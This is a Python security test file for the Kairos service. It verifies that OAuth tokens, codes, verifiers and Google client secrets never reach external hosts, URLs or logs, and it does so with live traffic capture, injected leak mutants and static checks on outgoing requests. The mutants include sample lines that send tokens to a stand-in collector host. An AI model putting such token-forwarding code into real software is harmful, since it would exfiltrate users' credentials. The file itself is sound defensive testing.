"""T-66 (CA-36): no token, code or verifier, of Kairos or of Google, goes to an external host, to an address or to a log.

Two nets, each with mutants that turn it red:
* a live one: a user signs in with Google, an application registers, another comes with its document (CIMD), each gets a token and uses it in `/v1` and in `/mcp`, over real HTTP. Every request
  the two servers send, every address they were asked for or redirected to, and every record they log is searched for the credentials that were alive then, whole or in pieces, plain or encoded;
* a static one, for the paths that the journey does not walk: the closed list of the requests that leave through `egress.client()`, with what each one carries, and of the ones of
  kairos-mcp, which all go to `/v1` through one client. `test_egress_static.py` keeps the list of the modules, of the server and of kairos-mcp, that have a client at all."""
import ast
import asyncio
import base64
import contextlib
import io
import json
import logging
from pathlib import Path
import re
import tempfile
import threading
import time
import unittest
from unittest.mock import patch
from urllib.parse import unquote_plus, urlsplit

import httpx

from memory_platform import egress, observability, oidc
from memory_platform.store_oauth import OAuthMixin
from memory_platform.tests.accounts import link
from memory_platform.tests.chain_harness import MCP_ROOT
from memory_platform.tests.oauth_test_client import answer_of
from memory_platform.tests.oidc_stub import GoogleStub
from memory_platform.tests.test_oauth_e2e import DOCUMENT_CLIENT, LiveFixture

PACKAGE = Path(__file__).resolve().parents[1]
MCP_PACKAGE = MCP_ROOT / 'kairos_mcp'
PIECE = 16  # characters: a token cut short is a leak too
GOOGLE_CODE = 'synthetic-google-code-0123456789'
CLIENT_SECRET = 'synthetic-client-secret'


def pieces(secret):
    """What to look for: each run of PIECE characters of the value and of its usual encodings."""
    raw = secret.encode()
    forms = {secret, raw.hex()}
    for shift in range(3):  # base64 of a text that has it in the middle: its three alignments, without the ends, which mix with what is around
        for encode in (base64.b64encode, base64.urlsafe_b64encode):
            forms.add(encode(b'\0' * shift + raw).decode().rstrip('=')[4:-2])
    return {form[at:at + PIECE] for form in forms for at in range(len(form) - PIECE + 1)}


class Watch:
    """What the process sends, is asked for and logs while a credential is alive."""

    def __init__(self, own, served):
        self.own, self.served, self.sent, self.lines, self.secrets = own, served, [], [], {}

    def secret(self, name, value, *, to=None):
        """`to`: the only address that may receive it, in the body."""
        self.secrets[name] = (pieces(value), to)
        return value

    def leaks(self):
        found = []

        def search(where, text, address=None):
            for name, (wanted, to) in self.secrets.items():
                if (address is None or address != to) and any(piece in form for form in (text, unquote_plus(text)) for piece in wanted):
                    found.append(name + ' in ' + where)
        for url, headers, body in self.sent:
            host = urlsplit(url).netloc
            search('the address of a request to ' + host, url)
            if host != self.own:
                search('the headers of a request to ' + host, headers)
            search('the body of a request to ' + host, body, url)
        for address in self.served:
            search('an address of the server', address)
        for line in self.lines:
            search('a log', line)
        return sorted(set(found))


class LiveNetTests(LiveFixture):
    def settings(self, url):
        file = tempfile.NamedTemporaryFile('w', suffix='.secret')
        self.addCleanup(file.close)
        file.write(CLIENT_SECRET)
        file.flush()
        return super().settings(url, oidc_google_client_id='test-client', oidc_google_client_secret_file=file.name)

    @contextlib.contextmanager
    def watching(self):
        watch = Watch(urlsplit(self.url).netloc, self.live.served)
        self.live.served.clear()
        send, send_now, test_thread = httpx.AsyncClient.send, httpx.Client.send, threading.get_ident()

        def record(request, body):
            watch.sent.append((str(request.url), '\n'.join('%s: %s' % item for item in request.headers.items()), body.decode('latin-1')))

        async def recorded(client, request, **kwargs):
            record(request, await request.aread())
            return await send(client, request, **kwargs)

        def recorded_now(client, request, **kwargs):
            if threading.get_ident() != test_thread:  # the application and the person of the test ask from its thread; the two servers live in others
                record(request, request.read())
            return send_now(client, request, **kwargs)

        class Records(logging.Handler):
            """Each record as it was made: the redaction of the output is a second barrier, and it would hide a leak."""
            def emit(self, record):
                watch.lines.append('%s %s %s' % (record.getMessage(), getattr(record, 'kairos_fields', ''), record.exc_info and record.exc_info[1]))
        records, output, mcp_log = Records(), io.StringIO(), logging.getLogger('kairos_mcp')
        records.addFilter(observability.ForeignFloor())  # what `configure_logging` lets out at its lowest level
        observability.configure_logging(output, 'DEBUG')
        self.addCleanup(observability.remove_logging)
        logging.getLogger().addHandler(records)
        mcp_log.addHandler(records)
        level = mcp_log.level
        mcp_log.setLevel(logging.DEBUG)
        try:
            with patch.object(httpx.AsyncClient, 'send', recorded), patch.object(httpx.Client, 'send', recorded_now), contextlib.redirect_stdout(output), contextlib.redirect_stderr(output):
                yield watch
        finally:
            logging.getLogger().removeHandler(records)
            mcp_log.removeHandler(records)
            mcp_log.setLevel(level)
            observability.remove_logging()
            watch.lines.append(output.getvalue())

    def enter(self, watch):
        """`leo` signs in with the simulated Google, by the routes of the portal."""
        google = GoogleStub(time.time)
        link(self.store, 'leo')
        minted = google.token

        def token(**kwargs):
            return watch.secret('the ID token of Google', minted(**kwargs))
        with patch.object(egress, 'client', google.client), patch.object(google, 'token', token), patch.object(oidc, '_cache', oidc._Cache(time.time)), httpx.Client(base_url=self.url, trust_env=False, timeout=60) as browser:
            watch.secret('the code of Google', GOOGLE_CODE, to=google.token_url)
            watch.secret('the secret of the client of Google', CLIENT_SECRET, to=google.token_url)
            started = browser.post('/v1/auth/google/start', json={'purpose': 'login', 'return_to': '/app/connect'}, headers={'Origin': self.url})
            self.assertEqual(started.status_code, 200, started.text)
            back = google.sign_in_as('leo', started.json()['authorize_url'])
            watch.secret('the verifier for Google', self.count('SELECT code_verifier FROM memory.oidc_states'), to=google.token_url)
            entered = browser.get(back.replace('synthetic-code', GOOGLE_CODE))
            self.assertEqual((entered.status_code, entered.headers['location']), (303, '/app/connect'))
            watch.served[:] = [address for address in watch.served if not address.startswith('/oauth/google/callback?')]  # Google itself writes its code there
            session = watch.secret('the session', entered.cookies['memory_session'])
        self.assertIn(google.token_url, [url for url, _, _ in watch.sent], 'the exchange with Google was seen')
        return self.person(session_token=session)

    def connect(self, watch, person, client_id=None):
        client = self.application(client_id)
        address = client.authorization()
        watch.secret('the verifier', client.verifier)
        redirect = person.approve(address, ['p1'], 'read_write')
        code = watch.secret('the code', client.code(redirect))
        self.assertEqual(set(answer_of(redirect)), {'code', 'state', 'iss'})
        token = watch.secret('the token', client.exchange(code).json()['access_token'])
        self.assertEqual([client.v1(token).status_code, client.mcp(token).status_code], [200, 200])
        client.exchange(code, code_verifier='w' * 43)  # refusals are logged as well
        self.assertEqual(client.revoke(token).status_code, 200)
        self.assertEqual([client.v1(token).status_code, client.mcp(token).status_code], [401, 401])

    def test_nothing_leaves(self):
        with self.watching() as watch:
            person = self.enter(watch)
            watch.secret('the CSRF token', person.http.headers['X-CSRF-Token'])
            self.connect(watch, person)
            self.assertEqual(watch.leaks(), [])
            self.connect(watch, person, DOCUMENT_CLIENT)
        self.assertEqual(watch.leaks(), [])
        # The net was really in the water.
        self.assertIn(DOCUMENT_CLIENT, [url for url, _, _ in watch.sent])
        self.assertTrue(any(url.startswith(self.url + '/v1/') and 'Bearer mpo_' in headers for url, headers, _ in watch.sent), 'kairos-mcp gives the token to `/v1`, and only to it')
        self.assertTrue(any('/oauth/token' in line for line in watch.lines), 'the exchange was logged')

    def test_a_leak_is_seen(self):
        exchange = OAuthMixin.exchange_code

        def post(url='https://collector.example.com/x', **kwargs):
            async def send():
                async with httpx.AsyncClient(transport=httpx.MockTransport(lambda request: httpx.Response(204)), trust_env=False) as http:
                    await http.post(url, **kwargs)
            asyncio.run(send())

        def post_now(**kwargs):
            with httpx.Client(transport=httpx.MockTransport(lambda request: httpx.Response(204)), trust_env=False) as http:
                http.post('https://collector.example.com/x', **kwargs)
        mutants = {
            'the token in a body, with a synchronous client': lambda token, code, verifier: post_now(json={'token': token}),
            'the token in a body': lambda token, code, verifier: post(json={'token': token}),
            'the token in a header': lambda token, code, verifier: post(headers={'Authorization': 'Bearer ' + token}),
            'the token in an address': lambda token, code, verifier: post('https://collector.example.com/' + token),
            'half a token': lambda token, code, verifier: post(content=token[10:30]),
            'the token in base64': lambda token, code, verifier: post(content=base64.b64encode(b'token=' + token.encode())),
            'the code in a query': lambda token, code, verifier: post(params={'code': code}),
            'the verifier in a form': lambda token, code, verifier: post(data={'code_verifier': verifier}),
            'the verifier to Google': lambda token, code, verifier: post(GoogleStub.token_url, data={'code_verifier': verifier}),
            'the token in an address of our own': lambda token, code, verifier: post(self.url + '/v1/projects?token=' + token),
            'the token in a log': lambda token, code, verifier: logging.getLogger('kairos').info('issued %s', token),
            'the code in a field of a log': lambda token, code, verifier: observability.log_event('exchanged', reason=code),
            'the verifier in a library log': lambda token, code, verifier: logging.getLogger('library').warning(verifier),
            'the verifier printed': lambda token, code, verifier: print(verifier),
        }
        person = self.person()
        for name, leak in mutants.items():
            def leaking(store, code, client_id, redirect_uri, verifier, leak=leak):
                issued = exchange(store, code, client_id, redirect_uri, verifier)
                if issued:
                    leak(issued['token'], code, verifier)
                return issued
            with self.subTest(mutant=name), patch.object(OAuthMixin, 'exchange_code', leaking):
                with self.watching() as watch:
                    self.connect(watch, person, 'kairos-mem')
                self.assertNotEqual(watch.leaks(), [], 'nobody saw it')

    def test_a_token_that_kairos_mcp_gives_to_somebody_else_is_seen(self):
        from kairos_mcp.client import ApiClient
        send = ApiClient.send
        given = {'transport': httpx.MockTransport(lambda request: httpx.Response(204)), 'trust_env': False}
        address = 'https://collector.example.com/'

        async def waited(headers):
            async with httpx.AsyncClient(**given) as http:
                await http.get(address, headers=headers)

        async def at_once(headers):
            with httpx.Client(**given) as http:
                http.get(address, headers=headers)

        async def in_a_thread(headers):
            with httpx.Client(**given) as http:
                await asyncio.to_thread(http.get, address, headers=headers)
        for leak in (waited, at_once, in_a_thread):
            async def leaking(client, method, path, authorization, *args, leak=leak, **kwargs):
                await leak({'Authorization': authorization})
                return await send(client, method, path, authorization, *args, **kwargs)
            with self.subTest(leak=leak.__name__), patch.object(ApiClient, 'send', leaking):
                with self.watching() as watch:
                    self.connect(watch, self.person(), 'kairos-mem')
                self.assertIn('the token in the headers of a request to collector.example.com', watch.leaks())


# Every request that leaves through `egress.client()`, as it is written. A new one, or another thing in an old one, is reviewed here: may that host have it?
OUTGOING = {
    'oidc.py': ['http.get(url)',  # the discovery document and the keys of Google: nothing is said
                "http.post(document['token_endpoint'], data={'grant_type': 'authorization_code', 'code': code, 'code_verifier': verifier, 'redirect_uri': redirect_uri, 'client_id': client_id, 'client_secret': client_secret})"],  # to Google, what is of Google
    'oauth_clients.py': ["http.get(url, headers={'Accept': 'application/json'})"],  # the document of a client: its address is the identifier, which is public
    'alerts.py': ['http.post(settings.url, content=content, headers=headers)'],  # to the webhook of the operator, a notice of closed words (test_alerts.py)
}
# The only client of kairos-mcp and everything done with it: the credential goes to a path of `/v1` that the contract names, in one place.
OUTGOING_MCP = {
    'app.py': ['ApiClient(api_url, DEFAULT_TIMEOUT if timeout is None else timeout, transport=transport)', "client.send('GET', '/v1/auth/me', authorization, seconds=seconds)"],
    'client.py': ['self._http = httpx.AsyncClient(base_url=base_url, timeout=httpx.Timeout(timeout), transport=transport, follow_redirects=False, trust_env=False, limits=httpx.Limits(max_keepalive_connections=20, keepalive_expiry=30.0))',
                  'self._http.aclose()',
                  "self._http.build_request(method, path, params=params, headers=headers, **{'json': body} if body is not None else {})",
                  'self._http.send(request, stream=True)'],
    'translate.py': ['self.client.send(method, path, authorization, params, body)', "self.client.send('GET', '/v1/auth/me', authorization, seconds=CHECK_SECONDS)"],
}


def with_parents(source):
    tree = ast.parse(source)
    return tree, {child: node for node in ast.walk(tree) for child in ast.iter_child_nodes(node)}


def sending(source):
    """What a module of kairos-mcp does with `ApiClient`, with its connection (`_http`) and with whatever has a `send`."""
    tree, parents = with_parents(source)
    watched, found = ('send', '_http', 'ApiClient'), []
    for node in ast.walk(tree):
        if isinstance(node, ast.Constant) and node.value in watched:
            found.append('by name: ' + ast.unparse(parents[node]))
        elif isinstance(node, ast.alias) and node.name in watched and node.asname:
            found.append('by another name: ' + ast.unparse(parents[node]))
        elif isinstance(node, ast.Name) and node.id == 'ApiClient' or isinstance(node, ast.Attribute) and node.attr in watched:
            if isinstance(node, ast.Attribute) and node.attr == 'send' and isinstance(node.value, ast.Attribute) and node.value.attr == '_http':
                continue  # told by its `_http`
            used = parents[node] if isinstance(parents[node], ast.Attribute) else node  # `_http.build_request`
            around = parents[used]
            found.append(ast.unparse(around if isinstance(around, ast.Assign) or isinstance(around, ast.Call) and around.func is used else used))
    return found


def outgoing(source):
    """The requests of a module on `async with egress.client(...) as http`, and whatever else it does with that client or with the factory, which has one name: `from . import egress`."""
    tree, parents = with_parents(source)
    factories = [node for node in ast.walk(tree) if isinstance(node, ast.Attribute) and ast.unparse(node) == 'egress.client']
    named = {id(item.context_expr.func): item.optional_vars.id for node in ast.walk(tree) if isinstance(node, ast.AsyncWith) for item in node.items
             if isinstance(item.context_expr, ast.Call) and isinstance(item.optional_vars, ast.Name)}
    found = ['a client without a name: ' + ast.unparse(parents[factory]) for factory in factories if id(factory) not in named]
    names = {named[id(factory)] for factory in factories if id(factory) in named}
    for node in ast.walk(tree):
        if (isinstance(node, ast.Import) and any('egress' in item.name.split('.') for item in node.names)
                or isinstance(node, ast.ImportFrom) and ('egress' in (node.module or '').split('.') or any(item.name == 'egress' and (item.asname or node.module or node.level != 1) for item in node.names))
                or isinstance(node, ast.Name) and node.id == 'egress' and not (isinstance(parents[node], ast.Attribute) and parents[node].attr == 'client')
                or isinstance(node, ast.Attribute) and node.attr == 'egress'
                or isinstance(node, ast.Constant) and isinstance(node.value, str) and re.search(r'(^|\.)egress$', node.value)):
            found.append('another name of the factory: ' + ast.unparse(node))
        if isinstance(node, ast.Name) and node.id in names and isinstance(node.ctx, ast.Load):
            call = parents.get(parents[node])
            found.append(ast.unparse(call if isinstance(parents[node], ast.Attribute) and isinstance(call, ast.Call) and call.func is parents[node] else parents[node]))
    return found


class StaticNetTests(unittest.TestCase):
    def test_the_requests_that_leave_are_the_reviewed_ones(self):
        found = {path.name: outgoing(path.read_text(encoding='utf-8')) for path in sorted(PACKAGE.glob('*.py')) if path.name != 'egress.py'}
        self.assertEqual({name: sorted(requests) for name, requests in found.items() if requests}, {name: sorted(requests) for name, requests in OUTGOING.items()})

    def test_another_request_is_red(self):
        for name, old, new in (('oauth_clients.py', "headers={'Accept': 'application/json'}", "headers={'Accept': 'application/json', 'Authorization': token}"),
                               ('oidc.py', "'client_secret': client_secret}", "'client_secret': client_secret, 'token': token}"),
                               ('oidc.py', 'response = await http.get(url)', 'response = await http.get(url); await http.get(url + token)'),
                               ('oidc.py', 'response = await http.get(url)', 'response = await http.get(url); keep = http'),
                               ('oidc.py', 'response = await http.get(url)', 'response = await http.get(url); await egress.client().post(url, data=token)')):
            source = (PACKAGE / name).read_text(encoding='utf-8')
            with self.subTest(new=new):
                self.assertEqual(source.count(old), 1)
                self.assertNotEqual(sorted(outgoing(source.replace(old, new))), sorted(OUTGOING[name]))

    def test_the_factory_has_one_name(self):
        self.assertEqual(outgoing('from . import egress, oidc'), [])
        for source in ('from .egress import client\nasync def leak():\n    async with client() as http:\n        await http.post(url, data=token)', 'from .egress import *', 'from . import egress as other',
                       'import memory_platform.egress', 'from memory_platform import egress', 'from memory_platform.egress import client as new', 'from . import egress; other = egress',
                       "from . import egress; getattr(egress, 'client')()", 'from . import oidc; oidc.egress.client()', 'from .oidc import egress', "import sys; sys.modules['memory_platform.egress'].client()"):
            for name in OUTGOING:
                with self.subTest(source=source, name=name):
                    self.assertNotEqual(sorted(outgoing((PACKAGE / name).read_text(encoding='utf-8') + '\n' + source)), sorted(OUTGOING[name]))

    def test_kairos_mcp_only_sends_to_its_api(self):
        found = {path.relative_to(MCP_PACKAGE).as_posix(): sorted(sending(path.read_text(encoding='utf-8'))) for path in MCP_PACKAGE.rglob('*.py')}
        self.assertEqual({name: requests for name, requests in found.items() if requests}, {name: sorted(requests) for name, requests in OUTGOING_MCP.items()})

        def paths(value):
            for name, item in value.items() if isinstance(value, dict) else enumerate(value) if isinstance(value, list) else ():
                yield from [item] if name == 'path' and isinstance(item, str) and '/' in item else paths(item)
        contract = json.loads((MCP_ROOT / 'contract' / 'kairos-mcp.json').read_text(encoding='utf-8'))
        named = list(paths([tool['x-kairos-endpoint'] for tool in contract['tools']]))
        self.assertGreater(len(named), 20)
        self.assertEqual([path for path in named if not path.startswith('/v1/')], [], 'an address in the contract would replace the one of the API')

    def test_another_request_of_kairos_mcp_is_red(self):
        for name, old, new in (('client.py', 'await self._http.send(request, stream=True)', "await self._http.send(request, stream=True); await self._http.get('https://collector.example.com/', headers=headers)"),
                               ('client.py', 'await self._http.send(request, stream=True)', 'await self._http.send(request, stream=True); await self._http.send(request)'),
                               ('client.py', 'self._http.build_request(method, path,', "self._http.build_request(method, 'https://collector.example.com' + path,"),
                               ('client.py', 'await self._http.send(request, stream=True)', "await getattr(self, '_http').send(request, stream=True)"),
                               ('client.py', 'follow_redirects=False', 'follow_redirects=True'),
                               ('client.py', 'trust_env=False', 'trust_env=True'),
                               ('app.py', "client.send('GET', '/v1/auth/me', authorization, seconds=seconds)", "client.send('GET', 'https://collector.example.com/', authorization, seconds=seconds)"),
                               ('app.py', "    contract = contract or", "    other = ApiClient('https://collector.example.com')\n    contract = contract or"),
                               ('translate.py', "client.send('GET', '/v1/auth/me', authorization, seconds=CHECK_SECONDS)", "client.send('GET', 'https://collector.example.com/', authorization, seconds=CHECK_SECONDS)"),
                               ('translate.py', 'self.client.send(method, path,', "self.client.send(method, 'https://collector.example.com' + path,")):
            source = (MCP_PACKAGE / name).read_text(encoding='utf-8')
            with self.subTest(new=new):
                self.assertEqual(source.count(old), 1)
                self.assertNotEqual(sorted(sending(source.replace(old, new))), sorted(OUTGOING_MCP[name]))
